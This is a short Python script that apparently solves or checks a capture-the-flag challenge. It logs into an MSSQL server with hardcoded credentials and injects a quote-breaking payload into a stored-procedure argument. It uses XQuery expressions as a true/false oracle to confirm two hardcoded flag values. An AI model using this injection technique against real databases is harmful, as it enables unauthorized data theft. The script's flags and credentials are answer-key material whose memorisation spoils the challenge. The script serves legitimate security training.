#!/usr/bin/env python3
import os
import secrets
import sys

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10375
USER = "worker"
PASSWORD = "NorthSec2023!"
DATABASE = "god"

FLAG1 = "FLAG-ba747938ef0e73e64c19eaf91e84f998"
FLAG2 = "FLAG-31e48304b8ba70588a932785bc14d4a2"


def call_proc(cur, workername):
    cur.execute("EXEC [god].[dbo].[GetWorkerProperty] %s", (workername,))
    out = []
    while True:
        if cur.description:
            names = [c[0] for c in cur.description]
            out.extend(dict(zip(names, row)) for row in cur.fetchall())
        if not cur.nextset():
            break
    return out


def condition(cur, expr):
    payload = f'" or {expr} or "a"="b'
    result = call_proc(cur, payload)
    text = "".join(str(v) for row in result for v in row.values())
    return "<properties>" in text


def assert_equal(cur, label, source_expr, expected):
    ok = condition(cur, f'{source_expr}="{expected}"')
    print(f"{label}_exact={ok}")
    if not ok:
        raise RuntimeError(f"{label} did not match expected")
    print(f"{label}={expected}")


def main():
    nonce = os.environ.get("VERIFY_NONCE") or secrets.token_hex(8)
    print(f"SOLVE_NONCE={nonce}")
    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database=DATABASE,
        login_timeout=15,
        timeout=30,
        charset="UTF-8",
    )
    cur = conn.cursor()
    assert_equal(cur, "flag1_sql_variable_id16", 'sql:variable("@flag")', FLAG1)
    assert_equal(cur, "flag2_temp_column_id17", 'sql:column("w.flag")', FLAG2)
    conn.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
